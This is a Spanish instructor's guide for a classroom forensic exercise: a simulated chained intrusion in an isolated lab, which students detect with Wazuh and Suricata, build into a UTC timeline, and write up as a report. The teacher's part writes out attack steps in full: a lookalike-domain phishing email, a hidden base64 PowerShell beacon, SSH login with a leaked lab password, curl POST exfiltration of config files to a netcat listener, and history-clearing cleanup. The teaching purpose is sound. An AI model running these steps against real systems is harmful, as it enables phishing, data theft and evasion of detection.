---
title: "Actividad 2.5 · Informe forense — resolución paso a paso (profesorado)"
modulo: "MP5021 Incidentes de Ciberseguridade · UD2 · CA2.5 (incidente complejo) · CA2.3 (seguridad física)"
duracion: "10 sesiones"
entorno: "labcyber completo · siem 172.21.10.10 (Wazuh, Suricata, MailHog) · win10 .20 · srvweb .30 · kali .100"
---

# Actividad 2.5 · Informe forense

**Qué se hace, en una frase:** el docente **detona un ataque encadenado** que mezcla lo digital con un
**acceso físico**; los grupos lo detectan, reconstruyen la **línea temporal en UTC**, custodian las evidencias y
entregan un **informe forense** con recomendaciones.

**Programación:** «Peche da unidade cunha simulación global: cada grupo recibe un "incidente complexo" (con
compoñente dixital e físico). Deben investigalo, documentalo e presentar un informe final con recomendacións».
Productos: *informe forense final do incidente simulado* y *reflexión sobre aprendizaxes e propostas de mellora*.

```text
   (noche anterior)                       (día del ejercicio)
acceso físico al CPD ─┐
con la tarjeta de     │   OSINT (2.3) ─▶ phishing ─▶ win10: PowerShell ─▶ srvweb: login con
Lucía Pena            │   credencial     (MailHog)    codificado            credencial filtrada
                      └──────────────────────────────────────────────────▶ exfiltración HTTP ─▶ limpieza
```

| Parte | Quién | Sesiones | Contenido |
|---|---|---|---|
| A | Docente | Antes de clase | Preparar detecciones y detonar el escenario anotando las horas reales |
| B | Alumnado | 5 | Detección, agrupación, línea temporal y custodia |
| C | Alumnado | 4 | Informe forense, revisión con IA y reflexión |
| D | Todos | 1 | Puesta en común y MTTD |

> Todo ocurre dentro de `labcyber`: los correos quedan en MailHog, los dominios son ficticios y la «exfiltración»
> va a kali.

---

# PARTE A · Docente: preparación y detonación

## Paso A.0 · Comprobaciones previas

```bash
# siem
sudo systemctl is-active wazuh-manager suricata
sudo /var/ossec/bin/agent_control -l                       # win10 y srvweb Active
curl -s -o /dev/null -w 'MailHog web: %{http_code}\n' http://172.21.10.10:8025
ss -tln | grep -E ':1025|:8025'                            # SMTP y web de MailHog
```

```bash
# srvweb
ls -l /var/log/auth.log                                    # si no existe: rsyslog o journald (guion 2.2)
id lpena                                                   # usuaria creada en la 2.3 (paso 0.4)
```

```bash
# kali
which swaks curl python3 nc
```

**Debes ver:** todo `active`, los dos agentes conectados, MailHog con `200` y escuchando en 1025 y 8025, y la
usuaria `lpena`. Recuerda también el **modo promiscuo** del siem y `HOME_NET` solo con los activos (guion 2.2):
sin eso Suricata no verá la exfiltración.

## Paso A.1 · El sensor de acceso físico (CA2.3)

El control de accesos se simula con un fichero de log en srvweb que lee el agente de Wazuh.

**1. En srvweb, crear el fichero y decirle al agente que lo lea:**

```bash
sudo touch /var/log/accesos_fisicos.log
sudo tee -a /var/ossec/etc/ossec.conf >/dev/null <<'EOF'
<ossec_config>
  <localfile>
    <log_format>syslog</log_format>
    <location>/var/log/accesos_fisicos.log</location>
  </localfile>
</ossec_config>
EOF
sudo systemctl restart wazuh-agent
sudo grep 'accesos_fisicos' /var/ossec/logs/ossec.log | tail -1    # «Analyzing file: …»
```

**2. En el siem, el decodificador** (`/var/ossec/etc/decoders/local_decoder.xml`):

```xml
<decoder name="accesofisico">
  <program_name>^accesofisico</program_name>
</decoder>

<decoder name="accesofisico-campos">
  <parent>accesofisico</parent>
  <regex>PUERTA=(\S+) TARJETA=(\S+) TITULAR=(\S+) RESULTADO=(\S+)</regex>
  <order>puerta,tarjeta,titular,resultado</order>
</decoder>
```

**3. En el siem, las reglas** (`/var/ossec/etc/rules/local_rules.xml`, IDs 1005xx libres):

```xml
<group name="local,acceso_fisico,">
  <rule id="100500" level="3">
    <decoded_as>accesofisico</decoded_as>
    <description>Acceso físico: $(puerta) · tarjeta $(tarjeta) ($(titular)) · $(resultado)</description>
  </rule>
  <rule id="100501" level="8">
    <if_sid>100500</if_sid>
    <field name="resultado">^DENEGADO$</field>
    <description>Acceso físico DENEGADO a $(puerta) con la tarjeta de $(titular)</description>
  </rule>
  <rule id="100502" level="12">
    <if_sid>100500</if_sid>
    <field name="puerta">^CPD$</field>
    <field name="resultado">^PERMITIDO$</field>
    <time>20:00-07:00</time>
    <description>Entrada al CPD fuera de horario con la tarjeta de $(titular)</description>
    <mitre><id>T1200</id></mitre>
  </rule>
</group>
```

> **Cuidado con `<time>`:** el formato documentado es `hh:mm-hh:mm` (24 h) y compara con la **hora del siem al procesar el evento**, no con la hora escrita en la
> línea. Si detonas por la mañana, la 100502 **no saltará**. Para la demo en horario de clase, cambia
> temporalmente el intervalo para que incluya la hora de la clase (por ejemplo `<time>09:00-15:00</time>`),
> reinicia el manager y explícalo al alumnado como «horario fuera de turno simulado». Al acabar, vuelve a
> `20:00-07:00`.

**4. Comprobar y cargar:**

```bash
sudo /var/ossec/bin/wazuh-analysisd -t        # sin ERROR
sudo systemctl restart wazuh-manager
sudo /var/ossec/bin/wazuh-logtest
```

Pegar en `wazuh-logtest`:

```text
Dec 10 02:14:07 srvweb accesofisico: PUERTA=CPD TARJETA=0457 TITULAR=lpena RESULTADO=PERMITIDO
```

**Debes ver:** fase 2 con `name: 'accesofisico'` y los cuatro campos; fase 3 con `id: '100500'`, o `100502` si
la hora del siem cae dentro del intervalo de `<time>`.

## Paso A.2 · Regla de Suricata para la exfiltración

> Si en el siem ya está el `custom.rules` completo del anexo del guion 2.2, esta regla (sid 1000030) ya está
> cargada: **no la añadas otra vez**, o Suricata dará el error *Duplicate signature*. Antes de añadirla,
> `grep -c 'sid:1000030' /etc/suricata/rules/custom.rules` debe dar `0`.

```bash
# siem
echo 'alert http $HOME_NET any -> $EXTERNAL_NET any (msg:"LAB posible exfiltracion: POST hacia el exterior"; flow:established,to_server; http.method; content:"POST"; classtype:policy-violation; sid:1000030; rev:1;)' | sudo tee -a /etc/suricata/rules/custom.rules
sudo suricata -T -c /etc/suricata/suricata.yaml | tail -1
sudo systemctl restart suricata
```

**Debes ver:** `Configuration provided was successfully loaded`. Con `HOME_NET` solo con los activos, srvweb
(.30) es «interna» y kali (.100) «externa», así que el POST de srvweb a kali cumple la regla.

## Paso A.3 · Preparar la hoja del docente

Es la «verdad» para corregir la línea temporal y calcular el MTTD. Antes de **cada** paso:

```bash
date -u +%FT%TZ
```

| # | Paso | Hora real UTC | Equipo |
|---|---|---|---|
| 0 | Acceso físico | | srvweb (log) |
| 2 | Phishing | | kali → MailHog |
| 3 | PowerShell | | win10 |
| 4 | Login con credencial | | kali → srvweb |
| 5 | Exfiltración | | srvweb → kali |
| 6 | Limpieza | | srvweb |

## Paso A.4 · Detonar el escenario

**Paso 0 · Acceso físico «la noche anterior»** (en srvweb). Se escribe primero la oficina y luego el CPD:

```bash
echo "$(date '+%b %e %H:%M:%S') srvweb accesofisico: PUERTA=OFICINA TARJETA=0457 TITULAR=lpena RESULTADO=PERMITIDO" | sudo tee -a /var/log/accesos_fisicos.log
sleep 30
echo "$(date '+%b %e %H:%M:%S') srvweb accesofisico: PUERTA=CPD TARJETA=0457 TITULAR=lpena RESULTADO=PERMITIDO" | sudo tee -a /var/log/accesos_fisicos.log
```

**Paso 1 · OSINT:** ya está hecho en la 2.3 (credencial `lpena / Marina2026!` filtrada).

**Paso 2 · Phishing a Lucía** (desde kali):

```bash
echo "Revisa las nóminas antes de las 12:00" > nominas.txt
swaks --server 172.21.10.10:1025 --to lucia.pena@tecnomarina.local \
  --from soporte@tecnomarina-soporte.local --header "Subject: Revisión urgente de nóminas" \
  --body "Abre el documento adjunto y confirma tus datos" --attach-type text/plain --attach @nominas.txt
```

Sin swaks, con curl:

```bash
printf 'From: soporte@tecnomarina-soporte.local\nTo: lucia.pena@tecnomarina.local\nSubject: Revision urgente de nominas\n\nAbre el documento adjunto y confirma tus datos.\n' > correo.txt
curl -s smtp://172.21.10.10:1025 --mail-from soporte@tecnomarina-soporte.local \
  --mail-rcpt lucia.pena@tecnomarina.local --upload-file correo.txt
```

**Debes ver:** el correo en `http://172.21.10.10:8025`.

**Paso 3 · Ejecución en win10.** Primero, en kali, un servidor que conteste a la «baliza»:

```bash
python3 -m http.server 8080        # dejar abierto
```

En win10, generar el comando codificado (PowerShell):

```powershell
$b64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Invoke-WebRequest -UseBasicParsing http://172.21.10.100:8080/beacon'))
powershell -nop -w hidden -enc $b64
```

**Debes ver:** en kali, una línea `GET /beacon` desde 172.21.10.20 (con un 404: es normal).

**Paso 4 · Acceso a srvweb con la credencial** (desde kali, un solo intento, sin fuerza bruta):

```bash
ssh lpena@172.21.10.30            # Marina2026!
```

**Paso 5 · Recolección y exfiltración.** En kali, en otra terminal, el receptor:

```bash
nc -lvnp 8081 > recibido.bin
```

En la sesión SSH como `lpena`:

```bash
tar czf /tmp/.b.tgz /var/www/html/dvwa/config 2>/dev/null
curl -s -X POST --data-binary @/tmp/.b.tgz http://172.21.10.100:8081/up
```

(`curl` se quedará esperando respuesta: cortar con Ctrl+C a los pocos segundos. El POST ya ha salido.)

**Paso 6 · Limpieza del atacante:**

```bash
rm /tmp/.b.tgz; history -c; exit
```

**Al terminar:** parar `python3 -m http.server` y `nc` en kali.

---

# PARTE B · Alumnado: detección y línea temporal

Se reparte a los grupos **solo** esto: «Esta mañana Lucía Pena dice que recibió un correo raro. Investigad qué ha
pasado desde anoche en TecnoMariña». No se les da la lista de pasos.

## Paso B.1 · Buscar en cada fuente

| Fase | Fuente | Búsqueda en el panel (*Threat Hunting*) o comando |
|---|---|---|
| Físico | Wazuh (srvweb) | `rule.groups: "acceso_fisico"` → 100500 y **100502** |
| Phishing | MailHog `http://172.21.10.10:8025` | Correo a lucia.pena; remitente de dominio parecido (`tecnomarina-soporte`); urgencia |
| Ejecución | Wazuh + Sysmon (win10) | `agent.name: "win10" and data.win.eventdata.commandLine: *-enc*` (EID 1) · conexión a .100 (EID 3) |
| Acceso | Wazuh (srvweb) | `rule.id: 5715 and data.dstuser: "lpena"` → login correcto **sin** fuerza bruta previa |
| Exfiltración | Suricata / Wazuh | `data.alert.signature_id: 1000030` · `sudo grep 1000030 /var/log/suricata/fast.log` |
| Limpieza | srvweb | `sudo ls -la /tmp` · `last -i lpena` · `sudo cat /home/lpena/.bash_history` (vacío = sospechoso) |

**Debes ver** (el docente comprueba que cada grupo llega a esto):
- 100502 (o 100500) con la tarjeta 0457 de `lpena`.
- El correo en MailHog.
- El `powershell -nop -w hidden -enc …` en el evento de Sysmon.
- La alerta 5715 de `lpena` desde 172.21.10.100.
- La alerta de Suricata 1000030 de .30 a .100.
- El historial vacío de `lpena`.

## Paso B.2 · Decodificar el PowerShell

El comando codificado se lee así (en kali o en el siem):

```bash
echo '<cadena-base64>' | base64 -d | iconv -f UTF-16LE -t UTF-8; echo
```

**Debes ver:** `Invoke-WebRequest -UseBasicParsing http://172.21.10.100:8080/beacon` → el equipo de Lucía
contactó con kali.

## Paso B.3 · Exportar y ordenar lo de Wazuh

```bash
# siem
sudo jq -r 'select(.rule.level>=3 and (.agent.name=="srvweb" or .agent.name=="win10" or any(.rule.groups[]?; .=="suricata")))
  | [.timestamp, .agent.name, .rule.id, .rule.level, .rule.description] | @tsv' \
  /var/ossec/logs/alerts/alerts.json | sort > ~/linea_wazuh.tsv
column -t -s $'\t' ~/linea_wazuh.tsv | less -S
```

## Paso B.4 · Pasar todo a UTC

Cada fuente da la hora en un formato distinto: Wazuh y Suricata con desfase (`+0100`), `accesos_fisicos.log`
en **hora local sin zona**, MailHog en su interfaz. **Todo se pasa a UTC antes de ordenar**, anotando la fuente
y el formato original.

```bash
timedatectl | grep 'Time zone'                               # zona del equipo
date -u -d "2026-12-10T11:12:31.000+0100" +%FT%TZ            # con zona
date -u -d "Dec 10 02:14:07" +%FT%TZ                          # syslog sin zona: usa la zona del equipo
```

## Paso B.5 · Construir la línea temporal

| Hora UTC | Fuente (formato original) | Evento | Equipo | ATT&CK | Evidencia |
|---|---|---|---|---|---|
| 01:14:07 | accesos_fisicos.log (local, sin zona) | Entrada al CPD con la tarjeta de lpena | — | T1200 (físico) | Alerta 100502 |
| 09:58:12 | MailHog | Correo «Revisión urgente de nóminas» | — | T1566 | Captura del correo |
| 10:03:40 | Sysmon EID 1 (Wazuh, +0100) | `powershell -enc …` | win10 | T1059.001 | Alerta + commandLine |
| 10:21:05 | sshd (Wazuh) | Login de `lpena` desde .100 | srvweb | T1078 | 5715 |
| 10:23:50 | (inferido) | `tar` de la configuración de DVWA | srvweb | T1560 / T1005 | El POST lleva un `.tgz` |
| 10:24:30 | Suricata | POST hacia .100 | srvweb | T1048 | sid 1000030 |
| 10:25:10 | `.bash_history` vacío, `/tmp` limpio | Limpieza del atacante | srvweb | T1070.003 · T1070.004 | `ls -la /tmp`, historial vacío |

(Las horas son de ejemplo: las reales están en la hoja del docente.)

**Mapeo de la limpieza en ATT&CK v19** (error frecuente al corregir):

| Lo que hace el atacante | Técnica v19 | Táctica |
|---|---|---|
| `history -c`, borrar `~/.bash_history` | **T1070.003** Clear Command History | Stealth |
| `rm /tmp/.b.tgz` | **T1070.004** File Deletion | Stealth |
| `unset HISTFILE`, `set +o history` (que no se grabe) | **T1690** Prevent Command History Logging | Defense Impairment |
| `wevtutil cl Security` → evento **1102** | **T1685.005** Clear Windows Event Logs | Defense Impairment |
| Borrar `/var/log/auth.log` | **T1685.006** Clear Linux or Mac System Logs | Defense Impairment |
| Parar el agente de Wazuh o auditd | **T1685** Disable or Modify Tools | Defense Impairment |

Regla para recordarlo: **borrar rastros propios** (historial, ficheros) sigue en *Indicator Removal* (Stealth);
**anular o vaciar los registros del sistema** pasa a *Defense Impairment*. Si una entrega usa T1070.001 o
T1562.003 (versiones anteriores a v19), se acepta solo si indica la versión.

**Control (capa de IA):** si la IA ordena la línea, se verifican a mano la primera entrada, la última y tres al
azar. Si una falla, se rehace completa. Error típico: mezclar hora local y UTC e invertir el orden causal.

## Paso B.6 · Custodiar las evidencias

```bash
# srvweb
mkdir -p ~/evidencias
sudo cp /var/log/auth.log /var/log/accesos_fisicos.log ~/evidencias/
sudo cp /home/lpena/.bash_history ~/evidencias/bash_history_lpena 2>/dev/null
sudo chown -R $USER ~/evidencias
sha256sum ~/evidencias/* | tee ~/evidencias/HASHES.txt
# siem
mkdir -p ~/evidencias && sudo cp /var/log/suricata/fast.log ~/linea_wazuh.tsv ~/evidencias/ && sudo chown -R $USER ~/evidencias
sha256sum ~/evidencias/* | tee ~/evidencias/HASHES.txt
```

Hoja de custodia: qué evidencia, de qué equipo, quién la obtuvo, cuándo (UTC), con qué comando y su hash.

---

# PARTE C · Informe forense (entregable)

## Paso C.1 · Estructura del informe

1. **Resumen ejecutivo** (5 líneas, sin jerga): qué pasó, qué se vio afectado, qué se ha hecho y qué se recomienda.
2. **Alcance y fuentes** analizadas.
3. **Línea temporal** en UTC (paso B.5).
4. **Análisis por fase** con evidencias: acceso físico, phishing, ejecución, acceso con credencial, exfiltración y limpieza.
5. **Clasificación y criticidad** (taxonomía de la 2.1 y matriz de la 2.4): *Intrusión* → compromiso de cuenta +
   *Compromiso de la información* → exfiltración. Criticidad **alta/crítica**: se han exfiltrado datos de
   configuración del servidor web.
6. **Componente físico (CA2.3):** la tarjeta de lpena entró al CPD de madrugada mientras su credencial ya
   circulaba. Hipótesis a contrastar (no afirmar sin prueba): tarjeta clonada, préstamo de tarjeta o persona interna.
   Medidas: tarjeta + PIN, alerta en tiempo real fuera de horario, CCTV, revisión de altas y bajas de tarjetas.
7. **IOC:** IP 172.21.10.100, remitente `soporte@tecnomarina-soporte.local`, cadena `-enc` de PowerShell, URL `/up`,
   tarjeta 0457.
8. **Recomendaciones** priorizadas: rotar la credencial de lpena y limpiar el historial del repositorio (2.3), MFA en
   SSH, regla de acceso desde orígenes no habituales (2.2), bloqueo de salidas HTTP no autorizadas, concienciación
   en phishing (UD1).
9. **Lecciones aprendidas** y **reflexión** del grupo.
10. **Anexos:** evidencias con `HASHES.txt`, hoja de custodia, capturas y reglas usadas.

## Paso C.2 · Revisión con IA: el responsable que recibe el informe

Prompt orientativo (solo datos del laboratorio):

```text
Eres el responsable de seguridad de una empresa y te entregan este informe de incidente.
No lo reescribas. Señala: (1) afirmaciones que no tengan evidencia citada, (2) huecos en la
línea temporal, (3) recomendaciones que no se deriven de lo analizado. Una línea por punto.
```

Cada observación se resuelve: se añade la evidencia, se baja la afirmación a «hipótesis» o se justifica que no
procede. Se entrega la tabla de observaciones con la decisión tomada.

---

# PARTE D · Puesta en común y MTTD

**MTTD** (tiempo medio de detección) = hora de detección de cada fase (primer caso abierto o primera anotación del
grupo) − hora real del paso (hoja del docente).

| Fase | Hora real | Hora de detección del grupo | MTTD |
|---|---|---|---|

Comparar entre grupos. Suele tardar más en verse el **login correcto sin fuerza bruta** (5715, nivel 3): enlaza
con la regla propia de la 2.2 y con la idea de que lo que no alerta, no se ve.

---

# Lista de cotejo (CA2.5 y CA2.3 · TO)

| Ítem | Sí / No |
|---|---|
| Detecta las seis fases con evidencia de cada una | |
| Decodifica el PowerShell y lo relaciona con kali | |
| Integra el evento físico y lo correlaciona con lo digital (CA2.3) | |
| Línea temporal en UTC, con fuente y formato original, verificada | |
| Mapeo ATT&CK correcto (v19 o versión indicada) | |
| Evidencias con hash y hoja de custodia | |
| Hipótesis separadas de hechos | |
| Clasificación y criticidad coherentes con la 2.1 y la 2.4 | |
| Recomendaciones concretas y priorizadas | |
| Revisión con IA resuelta punto por punto | |
| Reflexión y propuestas de mejora | |

# Problemas frecuentes

| Síntoma | Causa | Solución |
|---|---|---|
| El acceso físico no aparece en Wazuh | El agente no lee el fichero | `grep accesos_fisicos /var/ossec/logs/ossec.log` en srvweb; revisar el `<localfile>` |
| Sale 100500 pero no 100502 | `<time>` compara con la hora del siem | Ajustar el intervalo para la demo (paso A.1) |
| `wazuh-logtest` no decodifica los campos | Falta un espacio o un campo en la línea | Copiar la línea exacta del paso A.1 |
| No sale la alerta 1000030 | Suricata no ve el tráfico o `HOME_NET` incluye a kali | Modo promiscuo y `HOME_NET` (guion 2.2) |
| El login de `lpena` no aparece | srvweb sin `auth.log` | rsyslog o journald (guion 2.2) |
| `swaks: command not found` | No instalado en kali | Usar la alternativa con `curl smtp://` |
| No aparece el evento de Sysmon | Sysmon sin instalar o canal no recogido | Guion 2.2, paso 0.6b |
| Horas desordenadas en la línea temporal | Mezcla de hora local y UTC | Paso B.4 |

# Referencias

- [MITRE ATT&CK](https://attack.mitre.org)
- [Wazuh · decoders personalizados](https://documentation.wazuh.com/current/user-manual/ruleset/decoders/custom.html)
- [Wazuh · sintaxis de reglas](https://documentation.wazuh.com/current/user-manual/ruleset/ruleset-xml-syntax/rules.html)
- [MailHog](https://github.com/mailhog/MailHog)
